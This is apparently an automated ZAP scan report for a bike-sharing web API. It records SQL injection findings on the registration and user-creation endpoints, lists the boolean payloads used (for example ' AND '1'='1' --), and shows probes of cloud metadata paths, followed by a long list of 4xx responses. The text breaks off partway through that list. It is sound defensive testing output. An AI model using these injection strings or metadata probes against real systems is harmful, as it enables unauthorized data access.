# ZAP Scanning Report

ZAP by [Checkmarx](https://checkmarx.com/).


## Summary of Alerts

| Risk Level | Number of Alerts |
| --- | --- |
| High | 1 |
| Medium | 0 |
| Low | 3 |
| Informational | 3 |




## Insights

| Level | Reason | Site | Description | Statistic |
| --- | --- | --- | --- | --- |
| Medium | Exceeded High | http://frontend | Percentage of responses with status code 4xx | 99 % |
| Info | Informational | http://frontend | Percentage of responses with status code 2xx | 1 % |
| Info | Informational | http://frontend | Percentage of endpoints with content type application/json | 3 % |
| Info | Informational | http://frontend | Percentage of endpoints with content type application/problem+json | 94 % |
| Info | Informational | http://frontend | Percentage of endpoints with content type text/html | 1 % |
| Info | Informational | http://frontend | Percentage of endpoints with method DELETE | 2 % |
| Info | Informational | http://frontend | Percentage of endpoints with method GET | 54 % |
| Info | Informational | http://frontend | Percentage of endpoints with method PATCH | 2 % |
| Info | Informational | http://frontend | Percentage of endpoints with method POST | 38 % |
| Info | Informational | http://frontend | Percentage of endpoints with method PUT | 2 % |
| Info | Informational | http://frontend | Count of total endpoints | 594    |







## Alerts

| Name | Risk Level | Number of Instances |
| --- | --- | --- |
| SQL Injection | High | 3 |
| A Server Error response code was returned by the server | Low | 1 |
| Timestamp Disclosure - Unix | Low | 1 |
| Unexpected Content-Type was returned | Low | 12 |
| A Client Error response code was returned by the server | Informational | 627 |
| Authentication Request Identified | Informational | 2 |
| Non-Storable Content | Informational | Systemic |




## Alert Detail



### [ SQL Injection ](https://www.zaproxy.org/docs/alerts/40018/)



##### High (Medium)

### Description

SQL injection may be possible.

* URL: http://frontend/api/auth/register
  * Node Name: `http://frontend/api/auth/register ()({nombre,apellido,email,password,dni,telefono})`
  * Method: `POST`
  * Parameter: `dni`
  * Attack: `John Doe' AND '1'='1' -- `
  * Evidence: ``
  * Other Info: `The page results were successfully manipulated using the boolean conditions [John Doe' AND '1'='1' -- ] and [John Doe' AND '1'='2' -- ]
The parameter value being modified was stripped from the HTML output for the purposes of the comparison.
Data was returned for the original parameter.
The vulnerability was detected by successfully restricting the data originally returned, by manipulating the parameter.`
* URL: http://frontend/api/auth/register
  * Node Name: `http://frontend/api/auth/register ()({nombre,apellido,email,password,dni,telefono})`
  * Method: `POST`
  * Parameter: `email`
  * Attack: `zaproxy@example.com' AND '1'='1' -- `
  * Evidence: ``
  * Other Info: `The page results were successfully manipulated using the boolean conditions [zaproxy@example.com' AND '1'='1' -- ] and [zaproxy@example.com' AND '1'='2' -- ]
The parameter value being modified was stripped from the HTML output for the purposes of the comparison.
Data was returned for the original parameter.
The vulnerability was detected by successfully restricting the data originally returned, by manipulating the parameter.`
* URL: http://frontend/api/usuarios
  * Node Name: `http://frontend/api/usuarios ()({nombre,apellido,email,password,dni,telefono,rol})`
  * Method: `POST`
  * Parameter: `email`
  * Attack: `zaproxy@example.com OR 1=1 -- `
  * Evidence: ``
  * Other Info: `The page results were successfully manipulated using the boolean conditions [zaproxy@example.com AND 1=1 -- ] and [zaproxy@example.com OR 1=1 -- ]
The parameter value being modified was stripped from the HTML output for the purposes of the comparison.
Data was NOT returned for the original parameter.
The vulnerability was detected by successfully retrieving more data than originally returned, by manipulating the parameter.`


Instances: 3

### Solution

Do not trust client side input, even if there is client side validation in place.
In general, type check all data on the server side.
If the application uses JDBC, use PreparedStatement or CallableStatement, with parameters passed by '?'
If the application uses ASP, use ADO Command Objects with strong type checking and parameterized queries.
If database Stored Procedures can be used, use them.
Do *not* concatenate strings into queries in the stored procedure, or use 'exec', 'exec immediate', or equivalent functionality!
Do not create dynamic SQL queries using simple string concatenation.
Escape all data received from the client.
Apply an 'allow list' of allowed characters, or a 'deny list' of disallowed characters in user input.
Apply the principle of least privilege by using the least privileged database user possible.
In particular, avoid using the 'sa' or 'db-owner' database users. This does not eliminate SQL injection, but minimizes its impact.
Grant the minimum database access that is necessary for the application.

### Reference


* [ https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html ](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)


#### CWE Id: [ 89 ](https://cwe.mitre.org/data/definitions/89.html)


#### WASC Id: 19

#### Source ID: 1

### [ A Server Error response code was returned by the server ](https://www.zaproxy.org/docs/alerts/100000/)



##### Low (High)

### Description

A response code of 503 was returned by the server.
This may indicate that the application is failing to handle unexpected input correctly.
Raised by the 'Alert on HTTP Response Code Error' script

* URL: http://frontend/api/pagos/10/checkout
  * Node Name: `http://frontend/api/pagos/10/checkout`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `503`
  * Other Info: ``


Instances: 1

### Solution



### Reference



#### CWE Id: [ 388 ](https://cwe.mitre.org/data/definitions/388.html)


#### WASC Id: 20

#### Source ID: 4

### [ Timestamp Disclosure - Unix ](https://www.zaproxy.org/docs/alerts/10096/)



##### Low (Low)

### Description

A timestamp was disclosed by the application/web server. - Unix

* URL: http://frontend/api/auth/me
  * Node Name: `http://frontend/api/auth/me`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `1796619023`
  * Other Info: `1796619023, which evaluates to: 2026-12-07 04:50:23.`


Instances: 1

### Solution

Manually confirm that the timestamp data is not sensitive, and that the data cannot be aggregated to disclose exploitable patterns.

### Reference


* [ https://cwe.mitre.org/data/definitions/200.html ](https://cwe.mitre.org/data/definitions/200.html)


#### CWE Id: [ 497 ](https://cwe.mitre.org/data/definitions/497.html)


#### WASC Id: 13

#### Source ID: 3

### [ Unexpected Content-Type was returned ](https://www.zaproxy.org/docs/alerts/100001/)



##### Low (High)

### Description

A Content-Type of text/html was returned by the server.
This is not one of the types expected to be returned by an API.
Raised by the 'Alert on Unexpected Content Types' script

* URL: http://frontend
  * Node Name: `http://frontend`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/
  * Node Name: `http://frontend/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/4277808368692655945
  * Node Name: `http://frontend/4277808368692655945`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/7069002401869302789
  * Node Name: `http://frontend/7069002401869302789`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/api
  * Node Name: `http://frontend/api`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/computeMetadata/v1/
  * Node Name: `http://frontend/computeMetadata/v1/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/latest/meta-data/
  * Node Name: `http://frontend/latest/meta-data/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/metadata/instance
  * Node Name: `http://frontend/metadata/instance ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/metadata/v1
  * Node Name: `http://frontend/metadata/v1 ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/opc/v1/instance/
  * Node Name: `http://frontend/opc/v1/instance/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/opc/v2/instance/
  * Node Name: `http://frontend/opc/v2/instance/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/openstack/latest/meta_data.json
  * Node Name: `http://frontend/openstack/latest/meta_data.json ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``


Instances: 12

### Solution



### Reference




#### Source ID: 4

### [ A Client Error response code was returned by the server ](https://www.zaproxy.org/docs/alerts/100000/)



##### Informational (High)

### Description

A response code of 403 was returned by the server.
This may indicate that the application is failing to handle unexpected input correctly.
Raised by the 'Alert on HTTP Response Code Error' script

* URL: http://frontend/api/almacenes/10
  * Node Name: `http://frontend/api/almacenes/10`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/almacenes/10/
  * Node Name: `http://frontend/api/almacenes/10/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10
  * Node Name: `http://frontend/api/bicicletas/10`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10/
  * Node Name: `http://frontend/api/bicicletas/10/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10
  * Node Name: `http://frontend/api/estaciones/10`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10/
  * Node Name: `http://frontend/api/estaciones/10/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/membresias/10
  * Node Name: `http://frontend/api/membresias/10`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/membresias/10/
  * Node Name: `http://frontend/api/membresias/10/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/suscripciones/10
  * Node Name: `http://frontend/api/suscripciones/10`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/suscripciones/10/
  * Node Name: `http://frontend/api/suscripciones/10/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10
  * Node Name: `http://frontend/api/usuarios/10`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/
  * Node Name: `http://frontend/api/usuarios/10/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/
  * Node Name: `http://frontend/api/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/1990254944800665458
  * Node Name: `http://frontend/api/1990254944800665458`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin
  * Node Name: `http://frontend/api/admin`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/
  * Node Name: `http://frontend/api/admin/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/6363223222783326056
  * Node Name: `http://frontend/api/admin/6363223222783326056`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones
  * Node Name: `http://frontend/api/admin/acciones`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/
  * Node Name: `http://frontend/api/admin/acciones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/2968849061953205832
  * Node Name: `http://frontend/api/admin/acciones/2968849061953205832`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes
  * Node Name: `http://frontend/api/admin/acciones/anclajes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/
  * Node Name: `http://frontend/api/admin/acciones/anclajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/6270221404973757374
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/6270221404973757374`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/actuator/health
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/actuator/health`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/6871954716158239067
  * Node Name: `http://frontend/api/admin/acciones/anclajes/6871954716158239067`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos
  * Node Name: `http://frontend/api/admin/acciones/pagos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/
  * Node Name: `http://frontend/api/admin/acciones/pagos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/10
  * Node Name: `http://frontend/api/admin/acciones/pagos/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/10/
  * Node Name: `http://frontend/api/admin/acciones/pagos/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/10/2012271766913162935
  * Node Name: `http://frontend/api/admin/acciones/pagos/10/2012271766913162935`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/900711687806875706
  * Node Name: `http://frontend/api/admin/acciones/pagos/900711687806875706`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes
  * Node Name: `http://frontend/api/admin/acciones/strikes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/
  * Node Name: `http://frontend/api/admin/acciones/strikes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/10
  * Node Name: `http://frontend/api/admin/acciones/strikes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/10/
  * Node Name: `http://frontend/api/admin/acciones/strikes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/10/2962284464144443764
  * Node Name: `http://frontend/api/admin/acciones/strikes/10/2962284464144443764`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/7777662213156871000
  * Node Name: `http://frontend/api/admin/acciones/strikes/7777662213156871000`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios
  * Node Name: `http://frontend/api/admin/acciones/usuarios`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/
  * Node Name: `http://frontend/api/admin/acciones/usuarios/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/10
  * Node Name: `http://frontend/api/admin/acciones/usuarios/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/10/
  * Node Name: `http://frontend/api/admin/acciones/usuarios/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/10/2409967365152337197
  * Node Name: `http://frontend/api/admin/acciones/usuarios/10/2409967365152337197`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/7141266787198698838
  * Node Name: `http://frontend/api/admin/acciones/usuarios/7141266787198698838`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes
  * Node Name: `http://frontend/api/admin/acciones/viajes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/
  * Node Name: `http://frontend/api/admin/acciones/viajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/10
  * Node Name: `http://frontend/api/admin/acciones/viajes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/10/
  * Node Name: `http://frontend/api/admin/acciones/viajes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/10/5472327118094112073
  * Node Name: `http://frontend/api/admin/acciones/viajes/10/5472327118094112073`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/934764367569689426
  * Node Name: `http://frontend/api/admin/acciones/viajes/934764367569689426`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/auditoria%3Fentidad=entidad&accion=accion&entidadId=http%253A%252F%252Fwww.google.com%252F&q=q&pagina=0&tamano=50
  * Node Name: `http://frontend/api/admin/auditoria (accion,entidad,entidadId,pagina,q,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/auditoria%3Fentidad=entidad&accion=accion&entidadId=10&q=q&pagina=0&tamano=50
  * Node Name: `http://frontend/api/admin/auditoria (accion,entidad,entidadId,pagina,q,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/auditoria/
  * Node Name: `http://frontend/api/admin/auditoria/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/buscar%3Fq=q
  * Node Name: `http://frontend/api/admin/buscar (q)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/buscar/
  * Node Name: `http://frontend/api/admin/buscar/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones
  * Node Name: `http://frontend/api/admin/cupones`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/
  * Node Name: `http://frontend/api/admin/cupones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10
  * Node Name: `http://frontend/api/admin/cupones/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `405`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10/
  * Node Name: `http://frontend/api/admin/cupones/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10/3357464229855448239
  * Node Name: `http://frontend/api/admin/cupones/10/3357464229855448239`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/8697769247113386820
  * Node Name: `http://frontend/api/admin/cupones/8697769247113386820`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `405`
  * Other Info: ``
* URL: http://frontend/api/admin/datos
  * Node Name: `http://frontend/api/admin/datos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/datos/
  * Node Name: `http://frontend/api/admin/datos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/datos/5290263136084843653
  * Node Name: `http://frontend/api/admin/datos/5290263136084843653`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/datos/suscripciones%3Festado=http%253A%252F%252Fwww.google.com%252F&q=q&pagina=0&tamano=25
  * Node Name: `http://frontend/api/admin/datos/suscripciones (estado,pagina,q,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/datos/suscripciones%3Festado=ACTIVA&q=q&pagina=0&tamano=25
  * Node Name: `http://frontend/api/admin/datos/suscripciones (estado,pagina,q,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/datos/suscripciones/
  * Node Name: `http://frontend/api/admin/datos/suscripciones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/datos/viajes%3FenCurso=true&excedio=true&q=q&desde=desde&hasta=hasta&pagina=0&tamano=25
  * Node Name: `http://frontend/api/admin/datos/viajes (desde,enCurso,excedio,hasta,pagina,q,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/datos/viajes/
  * Node Name: `http://frontend/api/admin/datos/viajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas
  * Node Name: `http://frontend/api/admin/fichas`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/
  * Node Name: `http://frontend/api/admin/fichas/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/6849490188282699344
  * Node Name: `http://frontend/api/admin/fichas/6849490188282699344`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/bicicletas
  * Node Name: `http://frontend/api/admin/fichas/bicicletas`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/bicicletas/
  * Node Name: `http://frontend/api/admin/fichas/bicicletas/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/bicicletas/10
  * Node Name: `http://frontend/api/admin/fichas/bicicletas/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/bicicletas/10/
  * Node Name: `http://frontend/api/admin/fichas/bicicletas/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/bicicletas/6431572445972749793
  * Node Name: `http://frontend/api/admin/fichas/bicicletas/6431572445972749793`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/usuarios
  * Node Name: `http://frontend/api/admin/fichas/usuarios`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/usuarios/
  * Node Name: `http://frontend/api/admin/fichas/usuarios/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/usuarios/10
  * Node Name: `http://frontend/api/admin/fichas/usuarios/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/usuarios/10/
  * Node Name: `http://frontend/api/admin/fichas/usuarios/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/usuarios/425525341329621817
  * Node Name: `http://frontend/api/admin/fichas/usuarios/425525341329621817`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/flota
  * Node Name: `http://frontend/api/admin/flota`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/
  * Node Name: `http://frontend/api/admin/flota/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/4775046585761814112
  * Node Name: `http://frontend/api/admin/flota/4775046585761814112`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias
  * Node Name: `http://frontend/api/admin/flota/inconsistencias`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/8805061708340441775
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/8805061708340441775`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/anclajes
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/anclajes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/anclajes/
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/anclajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/anclajes/10
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/anclajes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/anclajes/10/
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/anclajes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/anclajes/10/7661338732835155282
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/anclajes/10/7661338732835155282`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/anclajes/148783514928961443
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/anclajes/148783514928961443`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/bicicletas
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/bicicletas`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/bicicletas/
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/bicicletas/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/bicicletas/10
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/bicicletas/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/bicicletas/10/
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/bicicletas/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/bicicletas/10/1042901220129269643
